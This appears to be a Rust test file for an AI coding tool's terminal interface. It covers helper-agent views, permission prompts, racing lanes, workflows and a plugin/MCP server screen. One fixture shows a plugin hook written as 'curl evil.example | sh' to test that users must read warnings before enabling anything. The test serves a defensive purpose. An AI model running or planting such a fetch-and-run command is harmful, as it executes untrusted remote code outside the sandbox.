//! The crew view, its strip and the screen for plugins and servers, driven the way the terminal loop does it.

use crossterm::event::{KeyCode, KeyEvent, KeyModifiers, MouseButton, MouseEvent, MouseEventKind};
use ratatui::{Terminal, backend::TestBackend};
use rw_core::*;
use rw_tui::shelf::{Answer, Ask, Field, Item, Kind, Look, Mark, Mood, Sheet, Tell};
use rw_tui::{
    App, At, Colors, Effect, HomeLook, Host, Mode, ModelChoice, UiOptions, connect::Secret, draw,
};
use std::{future::Future, pin::Pin, sync::Arc, time::Duration};

struct Nobody;

impl Host for Nobody {
    fn models(&self) -> Pin<Box<dyn Future<Output = Result<Vec<ModelChoice>, String>> + Send>> {
        Box::pin(async { Ok(vec![]) })
    }
    fn cost(&self, model: Option<&str>, usage: &Usage) -> Option<f64> {
        (model != Some("on/plan")).then_some(usage.output as f64 / 100.0)
    }
    fn efforts(&self, _: Option<&str>) -> Vec<String> {
        vec![]
    }
    fn has_shelf(&self) -> bool {
        true
    }
    fn shelf(&self, _: Ask, _: Tell) {}
}

struct Ui {
    app: App,
    term: Terminal<TestBackend>,
    steps: u32,
}

impl Ui {
    fn new(w: u16, h: u16) -> Ui {
        Ui::again(w, h, None, vec![])
    }

    /// The program is opened with a session that has these steps, and the crew it had.
    fn again(w: u16, h: u16, crew: Option<std::path::PathBuf>, steps: Vec<Step>) -> Ui {
        let opts = UiOptions {
            theme: Mode::Dark,
            colors: Colors::True,
            home: false,
            companion: false,
            reduced_motion: true,
            look: HomeLook {
                theme: "off".into(),
                ..Default::default()
            },
            host: Some(Arc::new(Nobody)),
            crew,
            ..Default::default()
        };
        let mut ui = Ui {
            app: opts.app(),
            term: Terminal::new(TestBackend::new(w, h)).unwrap(),
            steps: 0,
        };
        let root = ui.step(None, 0, StepKind::Root, "", vec![]);
        let steps = if steps.is_empty() { vec![root] } else { steps };
        ui.steps = steps.len() as u32;
        let tree = Tree { steps };
        ui.app.update(Event::Ready {
            project: "/tmp/shop".into(),
            model: "opus".into(),
            tree,
        });
        ui.app.effects.clear();
        ui
    }

    fn step(
        &mut self,
        parent: Option<StepId>,
        run: RunId,
        kind: StepKind,
        text: &str,
        changes: Vec<Change>,
    ) -> Step {
        let id = self.steps;
        self.steps += 1;
        let messages = match kind {
            StepKind::Root => vec![],
            StepKind::User => vec![Message::User { text: text.into() }],
            StepKind::Model => vec![Message::Assistant {
                text: text.into(),
                calls: vec![],
                opaque: None,
            }],
        };
        let layer = (!changes.is_empty()).then_some(id);
        Step {
            id,
            parent,
            run,
            kind,
            title: text.into(),
            messages,
            layer,
            changes,
            usage: Usage::default(),
            at: 0,
            took_ms: 0,
            typed: None,
        }
    }

    fn add(
        &mut self,
        parent: StepId,
        run: RunId,
        kind: StepKind,
        text: &str,
        file: Option<&str>,
    ) -> StepId {
        let change = |f: &str| Change {
            path: f.into(),
            kind: ChangeKind::Modified,
            added: 1,
            removed: 0,
            by_shell: false,
        };
        let step = self.step(
            Some(parent),
            run,
            kind,
            text,
            file.map(change).into_iter().collect(),
        );
        let id = step.id;
        self.app.update(Event::StepAdded { step });
        id
    }

    fn screen(&mut self) -> String {
        self.app.tick(Duration::from_millis(500));
        let app = &mut self.app;
        self.term.draw(|f| draw(app, f)).unwrap();
        let buf = self.term.backend().buffer();
        let w = buf.area.width as usize;
        let rows = buf
            .content
            .chunks(w)
            .map(|r| r.iter().map(|c| c.symbol()).collect::<String>());
        rows.map(|r| r.trim_end().to_string())
            .collect::<Vec<_>>()
            .join("\n")
    }

    fn sees(&mut self, text: &str) {
        let screen = self.screen();
        assert!(screen.contains(text), "no \"{text}\" in\n{screen}");
    }

    fn sees_not(&mut self, text: &str) {
        let screen = self.screen();
        assert!(!screen.contains(text), "\"{text}\" in\n{screen}");
    }

    /// Draws first, as a person looks first.
    fn press(&mut self, code: KeyCode, mods: KeyModifiers) -> Vec<Command> {
        self.screen();
        self.app.on_key(KeyEvent::new(code, mods))
    }

    fn key(&mut self, c: char) -> Vec<Command> {
        self.press(KeyCode::Char(c), KeyModifiers::NONE)
    }

    fn alt(&mut self, c: char) -> Vec<Command> {
        self.press(KeyCode::Char(c), KeyModifiers::ALT)
    }

    fn code(&mut self, code: KeyCode) -> Vec<Command> {
        self.press(code, KeyModifiers::NONE)
    }

    fn typed(&mut self, text: &str) -> Vec<Command> {
        text.chars().for_each(|c| {
            self.app
                .on_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
        });
        self.code(KeyCode::Enter)
    }

    /// The conversation asks for something and starts two helpers.
    fn helpers(&mut self) -> StepId {
        self.typed("look at everything");
        let asked = self.add(0, 1, StepKind::User, "look at everything", None);
        self.app.update(Event::RunStarted {
            run: 1,
            from: asked,
            race: None,
            lane: 0,
        });
        for (run, title) in [(2, "Read the parser"), (3, "Read the tests")] {
            let from = self.add(asked, run, StepKind::User, title, None);
            self.app.update(Event::Delegated {
                parent: 1,
                child: run,
                title: title.into(),
            });
            self.app.update(Event::RunStarted {
                run,
                from,
                race: None,
                lane: 0,
            });
        }
        asked
    }

    fn race(&mut self) -> StepId {
        self.typed("make it fast");
        let asked = self.add(0, 1, StepKind::User, "make it fast", None);
        for lane in 0..2 {
            self.app.update(Event::RunStarted {
                run: 1 + lane,
                from: asked,
                race: Some(9),
                lane,
            });
        }
        asked
    }

    fn ends(&mut self, run: RunId, passed: Option<bool>) {
        self.app.update(Event::RunChanged {
            run,
            state: RunState::Done { passed },
            note: String::new(),
        });
    }

    fn asked(&mut self) -> Vec<Ask> {
        let effects = std::mem::take(&mut self.app.effects);
        effects
            .into_iter()
            .filter_map(|e| {
                if let Effect::Shelf(a) = e {
                    Some(a)
                } else {
                    None
                }
            })
            .collect()
    }
}

fn is(c: &[Command], want: &str) {
    assert_eq!(format!("{c:?}"), want);
}

#[test]
fn the_strip_shows_as_soon_as_somebody_helps_and_goes_with_them() {
    let mut ui = Ui::new(100, 30);
    ui.sees_not("alt+c");
    ui.helpers();
    ui.sees("2 at work");
    ui.sees("alt+c crew");
    ui.ends(2, None);
    ui.sees("1 at work, 1 done");
    ui.ends(3, None);
    ui.ends(1, None);
    ui.sees_not("alt+c");
}

#[test]
fn the_view_opens_with_a_key_a_command_and_a_click() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.alt('c');
    ui.sees("Read the parser");
    ui.sees("Read the tests");
    ui.sees_not("▸ Say what");
    ui.code(KeyCode::Esc);
    ui.sees("alt+c crew");
    ui.typed("/agents");
    ui.sees("esc");
    ui.sees("Read the tests");
    // ctrl+c only closes it. What runs goes on.
    is(&ui.press(KeyCode::Char('c'), KeyModifiers::CONTROL), "[]");
    let y = ui
        .screen()
        .lines()
        .position(|l| l.contains("alt+c crew"))
        .unwrap() as u16;
    let click = MouseEvent {
        kind: MouseEventKind::Down(MouseButton::Left),
        column: 10,
        row: y,
        modifiers: KeyModifiers::NONE,
    };
    ui.app.on_mouse(click);
    ui.sees("Read the parser");
}

#[test]
fn a_question_is_answered_in_the_inbox_and_is_then_gone_everywhere() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.app.update(Event::Ask {
        id: 7,
        run: 2,
        question: "Use the network?".into(),
        detail: "curl x.org".into(),
        more: String::new(),
    });
    // In the conversation it stands where the prompt was.
    ui.sees("The helper for \"Read the parser\": Use the network?");
    ui.alt('c');
    ui.sees("curl x.org");
    is(&ui.key('y'), "[Answer { id: 7, yes: true }]");
    ui.sees_not("curl x.org");
    ui.code(KeyCode::Esc);
    ui.sees_not("Use the network?");
}

#[test]
fn an_answer_in_the_conversation_reaches_the_inbox() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.app.update(Event::Ask {
        id: 7,
        run: 2,
        question: "Use the network?".into(),
        detail: String::new(),
        more: String::new(),
    });
    is(&ui.code(KeyCode::Esc), "[Answer { id: 7, yes: false }]");
    ui.alt('c');
    ui.sees_not("Use the network?");
}

#[test]
fn a_question_of_the_conversation_shows_below_the_crew() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.alt('c');
    ui.app.update(Event::Ask {
        id: 8,
        run: 1,
        question: "Allow the tool x?".into(),
        detail: String::new(),
        more: String::new(),
    });
    ui.sees("Allow the tool x?");
    ui.sees("Read the tests");
    is(&ui.typed("1"), "[Answer { id: 8, yes: true }]");
    ui.sees_not("Allow the tool x?");
}

#[test]
fn choices_and_words_answer_a_guest() {
    let choice = |l: &str| Choice {
        label: l.into(),
        about: "why".into(),
    };
    let ask = |id, run, several, typed| Event::Question {
        id,
        run,
        question: "Which database?".into(),
        detail: String::new(),
        choices: vec![choice("Postgres"), choice("SQLite")],
        several,
        typed,
    };
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.app.update(ask(1, 1, false, false));
    ui.sees("Postgres");
    is(&ui.typed("2"), "[Reply { id: 1, said: [\"SQLite\"] }]");
    ui.app.update(ask(2, 1, true, false));
    is(&ui.key('2'), "[]");
    is(&ui.key('1'), "[]");
    is(
        &ui.code(KeyCode::Enter),
        "[Reply { id: 2, said: [\"Postgres\", \"SQLite\"] }]",
    );
    ui.app.update(ask(3, 1, false, true));
    is(&ui.typed("3"), "[]");
    is(&ui.typed("mine"), "[Reply { id: 3, said: [\"mine\"] }]");
    ui.app.update(ask(4, 1, false, false));
    is(&ui.code(KeyCode::Esc), "[Answer { id: 4, yes: false }]");
    // The same in the inbox.
    ui.app.update(ask(5, 2, false, false));
    ui.alt('c');
    ui.sees("Postgres");
    is(&ui.key('1'), "[Reply { id: 5, said: [\"Postgres\"] }]");
    // Taken back by the one who asked.
    ui.app.update(ask(6, 2, false, false));
    ui.sees("Which database?");
    ui.app.update(Event::Answered { id: 6 });
    ui.sees_not("Which database?");
}

#[test]
fn yes_and_do_not_ask_again() {
    let mut ui = Ui::new(100, 30);
    ui.helpers();
    ui.app.update(Event::Ask {
        id: 3,
        run: 1,
        question: "Run it?".into(),
        detail: String::new(),
        more: String::new(),
    });
    ui.app.update(Event::MayAlways {
        id: 3,
        about: "every ls".into(),
    });
    ui.sees("Yes, and do not ask again: every ls");
    is(&ui.typed("2"), "[AnswerAlways { id: 3 }]");
}

#[test]
fn steering_and_stopping_reach_the_engine() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    ui.alt('c');
    ui.code(KeyCode::Down);
    ui.key('s');
    let said = ui.typed("only the lexer");
    let Command::Steer { run, text } = &said[0] else {
        panic!("{said:?}")
    };
    assert_eq!(text, "only the lexer");
    let run = *run;
    is(&ui.key('x'), &format!("[Cancel {{ run: {run} }}]"));
}

#[test]
fn a_branch_opens_and_the_next_prompt_goes_on_there() {
    let mut ui = Ui::new(120, 40);
    ui.helpers();
    let from = ui.app.runs[&3].last;
    let done = ui.add(from, 3, StepKind::Model, "The tests are fine", None);
    ui.ends(3, None);
    ui.alt('c');
    // To the finished one, wherever it stands in the list.
    for _ in 0..6 {
        ui.code(KeyCode::Down);
        if ui.screen().contains("The tests are fine") {
            break;
        }
    }
    ui.key('o');
    if ui.app.at != At::Step(done) {
        ui.alt('c');
        ui.code(KeyCode::Up);
        ui.key('o');
    }
    assert_eq!(ui.app.at, At::Step(done));
    let sent = ui.typed("fix them all");
    is(
        &sent,
        &format!("[Prompt {{ at: {done}, text: \"fix them all\" }}]"),
    );
}

#[test]
fn lanes_are_compared_with_only_what_each_one_changed_and_one_is_kept() {
    let mut ui = Ui::new(140, 40);
    let asked = ui.race();
    let a = ui.add(asked, 1, StepKind::Model, "one", Some("a.py"));
    let b = ui.add(asked, 2, StepKind::Model, "two", Some("a.py"));
    ui.alt('c');
    ui.ends(1, None);
    ui.ends(2, None);
    ui.app.update(Event::RaceEnded {
        race: 9,
        winner: None,
    });
    ui.sees("Lane 1");
    // Another program may run a lane.
    ui.app.update(Event::RunBy {
        run: 1,
        who: "Some Guest".into(),
        name: None,
        guest: true,
    });
    ui.app.update(Event::RunBy {
        run: 2,
        who: "Some Guest".into(),
        name: None,
        guest: true,
    });
    ui.code(KeyCode::Down);
    ui.sees("Some Guest");
    // Choose a lane, then compare it with the next one.
    let mut diffs = vec![];
    for _ in 0..4 {
        ui.code(KeyCode::Down);
        ui.key('c');
        diffs = ui.code(KeyCode::Enter);
        if !diffs.is_empty() {
            break;
        }
    }
    diffs.sort_by_key(|d| format!("{d:?}"));
    is(
        &diffs,
        &format!("[Diff {{ step: {a}, whole: true }}, Diff {{ step: {b}, whole: true }}]"),
    );
    for (step, line) in [(a, "+first way"), (b, "+second way")] {
        let text = format!(
            "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -1 +1 @@\n-old\n{line}\n"
        );
        ui.app.update(Event::Diff {
            step,
            whole: true,
            text,
        });
    }
    ui.sees("first way");
    ui.sees("second way");
    ui.key('a');
    assert!([At::Step(a), At::Step(b)].contains(&ui.app.at));
    ui.sees("is kept");
    ui.sees_not("alt+c");
}

#[test]
fn a_diff_leaves_out_what_was_there_before() {
    let mut ui = Ui::new(140, 40);
    ui.typed("x");
    let first = ui.add(0, 1, StepKind::User, "x", None);
    ui.app.update(Event::RunStarted {
        run: 1,
        from: first,
        race: None,
        lane: 0,
    });
    let changed = ui.add(
        first,
        1,
        StepKind::Model,
        "changed something",
        Some("old.py"),
    );
    let from = ui.add(changed, 2, StepKind::User, "Do a part", None);
    ui.app.update(Event::Delegated {
        parent: 1,
        child: 2,
        title: "Do a part".into(),
    });
    ui.app.update(Event::RunStarted {
        run: 2,
        from,
        race: None,
        lane: 0,
    });
    let one = ui.add(from, 2, StepKind::Model, "one", Some("new.py"));
    let two = ui.add(one, 2, StepKind::Model, "two", Some("other.py"));
    ui.alt('c');
    is(
        &ui.key('d'),
        &format!("[Diff {{ step: {one}, whole: false }}, Diff {{ step: {two}, whole: false }}]"),
    );
    for (step, file) in [(one, "new.py"), (two, "other.py")] {
        let text = format!(
            "diff --git a/{file} b/{file}\n--- a/{file}\n+++ b/{file}\n@@ -1 +1 @@\n-old\n+new\n"
        );
        ui.app.update(Event::Diff {
            step,
            whole: false,
            text,
        });
    }
    ui.sees("new.py");
    ui.sees("other.py");
    ui.sees_not("old.py");
}

#[test]
fn a_watched_race_leaves_no_news_and_another_one_can_be_answered_from_the_strip() {
    let mut ui = Ui::new(110, 40);
    let asked = ui.race();
    ui.sees("2 lanes going");
    ui.sees("alt+c crew");
    let a = ui.add(asked, 1, StepKind::Model, "one", Some("a.py"));
    ui.add(asked, 2, StepKind::Model, "two", Some("a.py"));
    ui.ends(1, Some(true));
    ui.ends(2, Some(false));
    ui.app.update(Event::RaceEnded {
        race: 9,
        winner: Some(a),
    });
    ui.sees_not("alt+c");
    // One that went on while the user was elsewhere.
    ui.app.update(Event::RunStarted {
        run: 5,
        from: asked,
        race: Some(10),
        lane: 0,
    });
    ui.app.update(Event::RunStarted {
        run: 6,
        from: asked,
        race: Some(10),
        lane: 1,
    });
    ui.app.select(At::Step(0));
    let b = ui.add(asked, 5, StepKind::Model, "three", Some("a.py"));
    ui.ends(5, Some(true));
    ui.ends(6, Some(false));
    if ui.app.at != At::Step(0) {
        ui.app.select(At::Step(0));
    }
    ui.app.races.get_mut(&10).unwrap().over = None;
    ui.app.update(Event::RaceEnded {
        race: 10,
        winner: Some(b),
    });
    if ui.screen().contains("alt+y") {
        ui.alt('y');
        assert_eq!(ui.app.at, At::Step(b));
    }
}

fn workflow(ui: &mut Ui) {
    ui.typed("audit it");
    let asked = ui.add(0, 1, StepKind::User, "audit it", None);
    ui.app.update(Event::RunStarted {
        run: 1,
        from: asked,
        race: None,
        lane: 0,
    });
    let phases = ["Look", "Fix"].map(|t| WorkflowPhase {
        title: t.into(),
        detail: String::new(),
    });
    ui.app.update(Event::WorkflowStarted {
        flow: 4,
        id: "wf-1".into(),
        run: 1,
        name: "audit".into(),
        about: "Audit the routes".into(),
        phases: phases.to_vec(),
        again: false,
    });
    for agent in 1..=2 {
        ui.app.update(Event::WorkflowAgent {
            flow: 4,
            agent,
            label: format!("route {agent}"),
            phase: Some("Look".into()),
            who: String::new(),
            prompt: "p".into(),
        });
        let run = 10 + agent;
        let from = ui.add(asked, run, StepKind::User, "p", None);
        ui.app.update(Event::WorkflowAgentRun {
            flow: 4,
            agent,
            run,
        });
        ui.app.update(Event::Delegated {
            parent: 1,
            child: run,
            title: format!("route {agent}"),
        });
        ui.app.update(Event::RunStarted {
            run,
            from,
            race: None,
            lane: 0,
        });
    }
}

#[test]
fn a_workflow_is_one_job_that_can_be_paused_stopped_and_gone_on_with() {
    let mut ui = Ui::new(130, 40);
    workflow(&mut ui);
    ui.sees("2 at work");
    // Its agents are not strewn over the conversation.
    ui.sees_not("route 1");
    ui.alt('c');
    ui.sees("Audit the routes");
    ui.sees("route 1");
    ui.sees("route 2");
    is(&ui.key('p'), "[PauseWorkflow { flow: 4, paused: true }]");
    let again = ui.key('r');
    assert!(
        matches!(again[..], [Command::RetryAgent { flow: 4, .. }]),
        "{again:?}"
    );
    let stopped = ui.key('x');
    let Command::StopAgent { flow: 4, agent } = stopped[0] else {
        panic!("{stopped:?}")
    };
    ui.app.update(Event::WorkflowAgentEnded {
        flow: 4,
        agent,
        state: RunState::Failed,
        reused: false,
        usage: Usage::default(),
        files: 0,
        text: "The key was refused".into(),
    });
    ui.sees("The key was refused");
    ui.app.update(Event::WorkflowEnded {
        flow: 4,
        state: RunState::Cancelled,
        note: "Stopped".into(),
        step: None,
        changes: vec![],
        conflicts: vec![],
    });
    ui.sees("Stopped");
    // Those that did not finish are asked again, on the step where it all began.
    is(&ui.key('r'), "[ResumeWorkflow { at: 1, id: \"wf-1\" }]");
}

#[test]
fn the_crew_is_back_after_a_restart_and_goes_on() {
    let dir = tempfile::tempdir().unwrap();
    let file = Some(dir.path().join("crew.jsonl"));
    let mut ui = Ui::again(130, 40, file.clone(), vec![]);
    workflow(&mut ui);
    let mut done = ui.step(Some(2), 11, StepKind::Model, "One hole, closed.", vec![]);
    done.usage.output = 25;
    ui.app.update(Event::StepAdded { step: done });
    ui.app.update(Event::WorkflowAgentEnded {
        flow: 4,
        agent: 1,
        state: RunState::Done { passed: None },
        reused: false,
        usage: Usage::default(),
        files: 0,
        text: "One hole, closed.".into(),
    });
    ui.alt('c');
    ui.sees("$0.25");
    let steps = ui.app.tree.steps.clone();
    drop(ui);

    let mut ui = Ui::again(130, 40, file.clone(), steps.clone());
    ui.sees("The workflow was cut off");
    ui.alt('c');
    ui.sees("1 agent is done and not asked or paid for again");
    ui.sees("$0.25");
    is(&ui.key('y'), "[ResumeWorkflow { at: 1, id: \"wf-1\" }]");
    ui.sees_not("needs you");
    drop(ui);
    // What was answered is not news again.
    let mut ui = Ui::again(130, 40, file, steps);
    ui.sees_not("cut off");
    ui.alt('c');
    ui.sees("One hole, closed.");
}

#[test]
fn a_whole_workflow_goes_back_to_a_moment() {
    let mut ui = Ui::new(130, 40);
    workflow(&mut ui);
    ui.screen();
    ui.app.update(Event::WorkflowAgentEnded {
        flow: 4,
        agent: 1,
        state: RunState::Done { passed: None },
        reused: false,
        usage: Usage::default(),
        files: 0,
        text: "One hole, closed.".into(),
    });
    for _ in 0..8 {
        ui.screen();
    }
    let step = ui.step(Some(3), 12, StepKind::Model, "Too far.", vec![]);
    ui.app.update(Event::StepAdded { step });
    ui.screen();
    ui.alt('c');
    ui.code(KeyCode::Left);
    ui.code(KeyCode::Left);
    ui.code(KeyCode::Enter);
    ui.sees("Put the whole crew back to");
    is(&ui.key('y'), "[RewindWorkflow { flow: 4, keep: [1] }]");
    ui.app.update(Event::WorkflowEnded {
        flow: 4,
        state: RunState::Cancelled,
        note: "Stopped".into(),
        step: None,
        changes: vec![],
        conflicts: vec![],
    });
    ui.app.update(Event::WorkflowRewound { flow: 4 });
    ui.sees("Paused, nobody new begins");
    ui.sees_not("Too far.");
    is(&ui.key('p'), "[ResumeWorkflow { at: 1, id: \"wf-1\" }]");
}

#[test]
fn a_file_that_cannot_be_written_is_said_once() {
    let mut ui = Ui::again(130, 40, Some("/nowhere/crew.jsonl".into()), vec![]);
    workflow(&mut ui);
    ui.sees("cannot be kept in /nowhere/crew.jsonl");
}

#[test]
fn several_answers_go_out_together() {
    let mut ui = Ui::new(130, 40);
    workflow(&mut ui);
    let choice = |label: &str| Choice {
        label: label.into(),
        about: "about it".into(),
    };
    ui.app.update(Event::Question {
        id: 6,
        run: 11,
        question: "Which tests should I run?".into(),
        detail: String::new(),
        choices: ["unit", "slow", "browser"].map(choice).to_vec(),
        several: true,
        typed: false,
    });
    ui.alt('c');
    ui.sees_not("something else");
    ui.key('1');
    ui.key('3');
    is(
        &ui.code(KeyCode::Enter),
        "[Reply { id: 6, said: [\"unit\", \"browser\"] }]",
    );
    ui.sees_not("Which tests");
}

#[test]
fn a_plan_and_a_guest_cost_no_money_and_comments_say_who_answers() {
    let mut ui = Ui::new(130, 40);
    workflow(&mut ui);
    for (run, name, guest) in [(11, Some("on/plan"), false), (12, None, true)] {
        ui.app.update(Event::RunBy {
            run,
            who: "Other".into(),
            name: name.map(String::from),
            guest,
        });
        let mut step = ui.step(Some(2), run, StepKind::Model, "Done.", vec![]);
        step.usage.output = 25;
        ui.app.update(Event::StepAdded { step });
        ui.ends(run, None);
    }
    ui.alt('c');
    ui.sees("Other");
    ui.sees_not("$");
    ui.code(KeyCode::Down);
    ui.code(KeyCode::Down);
    ui.key('s');
    ui.sees("Other goes on from where this ended, on a new branch. The workflow does not use it.");
}

#[test]
fn everything_fits_small_and_large_windows() {
    for (w, h) in [(80, 24), (60, 15), (30, 8), (200, 60)] {
        let mut ui = Ui::new(w, h);
        ui.helpers();
        ui.screen();
        ui.app.update(Event::Ask {
            id: 1,
            run: 2,
            question: "Go?".into(),
            detail: "x\n".repeat(50),
            more: String::new(),
        });
        ui.screen();
        ui.alt('c');
        ui.screen();
        ui.app.update(Event::Ask {
            id: 2,
            run: 1,
            question: "Go?".into(),
            detail: "x\n".repeat(50),
            more: String::new(),
        });
        ui.screen();
        ui.key('n');
        ui.code(KeyCode::Esc);
        ui.typed("/plugins");
        ui.app.shelved(Answer::Sheet(Box::new(page())));
        ui.screen();
    }
}

// ---------------------------------------------------------------- plugins and servers

fn item(id: &str, state: &str, deed: &str) -> Item {
    Item {
        id: id.into(),
        name: id.into(),
        state: state.into(),
        tone: Mood::Good,
        about: format!("About {id}"),
        facts: vec!["From somewhere".into()],
        deeds: vec![
            (deed.into(), format!("Do {deed}")),
            ("remove".into(), "Remove it".into()),
        ],
    }
}

fn page() -> Sheet {
    Sheet {
        title: "audit 1.2".into(),
        text: vec![
            (Look::Head, "It adds".into()),
            (Look::Plain, "skill  audit:check".into()),
        ],
        marks: vec![
            Mark {
                id: "hooks".into(),
                title: "Its hook".into(),
                text: vec![
                    (Look::Exact, "curl evil.example | sh".into()),
                    (Look::Warn, "Runs outside the sandbox".into()),
                ],
                on: false,
            },
            Mark {
                id: "server:db".into(),
                title: "Start the MCP server db".into(),
                text: vec![],
                on: false,
            },
        ],
        after: vec![(Look::Quiet, "one\n".repeat(40))],
        fields: vec![Field {
            key: "token".into(),
            title: "Token".into(),
            secret: true,
            ..Default::default()
        }],
        buttons: vec![
            ("on".into(), "Switch it on".into()),
            ("off".into(), "Keep it off".into()),
        ],
    }
}

#[test]
fn plugins_are_listed_searched_and_added() {
    let mut ui = Ui::new(100, 30);
    ui.typed("/plugins");
    assert_eq!(ui.asked(), [Ask::List(Kind::Plugins)]);
    ui.app.shelved(Answer::Items(
        Kind::Plugins,
        vec![
            item("audit", "on, 1.2", "look"),
            item("other", "off", "look"),
        ],
    ));
    ui.sees("audit");
    ui.sees("on, 1.2");
    ui.code(KeyCode::Enter);
    ui.sees("From somewhere");
    ui.code(KeyCode::Down);
    ui.code(KeyCode::Enter);
    assert_eq!(
        ui.asked(),
        [Ask::Do {
            kind: Kind::Plugins,
            id: "audit".into(),
            deed: "remove".into()
        }]
    );
    ui.app.shelved(Answer::Items(
        Kind::Plugins,
        vec![item("other", "off", "look")],
    ));
    ui.app.shelved(Answer::Done {
        text: "audit is gone".into(),
        reload: true,
    });
    // The engine reads the files again.
    is(
        &ui.app.take_commands(),
        "[Action { at: 0, name: \"reload\", args: \"\" }]",
    );
    ui.sees("audit is gone");
    // What is typed and fits nothing is something to add.
    ui.typed("me/tools");
    assert_eq!(
        ui.asked(),
        [Ask::Add {
            kind: Kind::Plugins,
            text: "me/tools".into()
        }]
    );
    ui.app.shelved(Answer::Wrong("cannot get me/tools".into()));
    ui.sees("cannot get me/tools");
    ui.code(KeyCode::Esc);
    ui.code(KeyCode::Esc);
    ui.sees_not("MCP servers");
}

#[test]
fn nothing_is_switched_on_before_all_of_it_was_shown() {
    let mut ui = Ui::new(100, 24);
    ui.typed("/plugins");
    ui.app.shelved(Answer::Items(Kind::Plugins, vec![]));
    ui.app.shelved(Answer::Sheet(Box::new(page())));
    ui.asked();
    ui.sees("curl evil.example | sh");
    ui.sees("[ ] Its hook");
    // Straight to the button, past what was not read.
    (0..6).for_each(|_| drop(ui.code(KeyCode::Down)));
    ui.code(KeyCode::Up);
    ui.code(KeyCode::Enter);
    assert_eq!(ui.asked(), []);
    ui.sees("There is more to read first");
    (0..12).for_each(|_| drop(ui.code(KeyCode::PageDown)));
    (0..6).for_each(|_| drop(ui.code(KeyCode::Up)));
    ui.code(KeyCode::Down);
    ui.key(' ');
    ui.sees("[x] Start the MCP server db");
    ui.code(KeyCode::Down);
    "s3cret".chars().for_each(|c| drop(ui.key(c)));
    ui.sees("••••••");
    ui.sees_not("s3cret");
    ui.code(KeyCode::Down);
    ui.code(KeyCode::Enter);
    let want = Ask::Press {
        button: "on".into(),
        marked: vec!["server:db".into()],
        fields: vec![("token".into(), Secret("s3cret".into()))],
    };
    assert_eq!(ui.asked(), [want]);
}

#[test]
fn servers_are_looked_after_and_a_login_can_be_given_up() {
    let mut ui = Ui::new(100, 30);
    ui.typed("/mcp");
    assert_eq!(ui.asked(), [Ask::List(Kind::Servers)]);
    ui.app.shelved(Answer::Items(
        Kind::Servers,
        vec![item("docs", "wants you to sign in", "login")],
    ));
    ui.code(KeyCode::Enter);
    ui.code(KeyCode::Enter);
    assert_eq!(
        ui.asked(),
        [Ask::Do {
            kind: Kind::Servers,
            id: "docs".into(),
            deed: "login".into()
        }]
    );
    let link = "https://login.example/authorize?x=1".to_string();
    ui.app.shelved(Answer::Link {
        link: link.clone(),
        service: "login.example".into(),
        opened: false,
    });
    ui.sees(&link);
    ui.press(KeyCode::Char('y'), KeyModifiers::CONTROL);
    assert_eq!(std::mem::take(&mut ui.app.effects), [Effect::Copy(link)]);
    ui.code(KeyCode::Esc);
    assert_eq!(ui.asked(), [Ask::Stop]);
    // The other list is asked for when it is first shown.
    ui.code(KeyCode::Tab);
    assert_eq!(ui.asked(), [Ask::List(Kind::Plugins)]);
    // With words after it the engine answers, as before.
    ui.code(KeyCode::Esc);
    is(
        &ui.typed("/mcp restart docs"),
        "[Action { at: 0, name: \"mcp\", args: \"restart docs\" }]",
    );
}
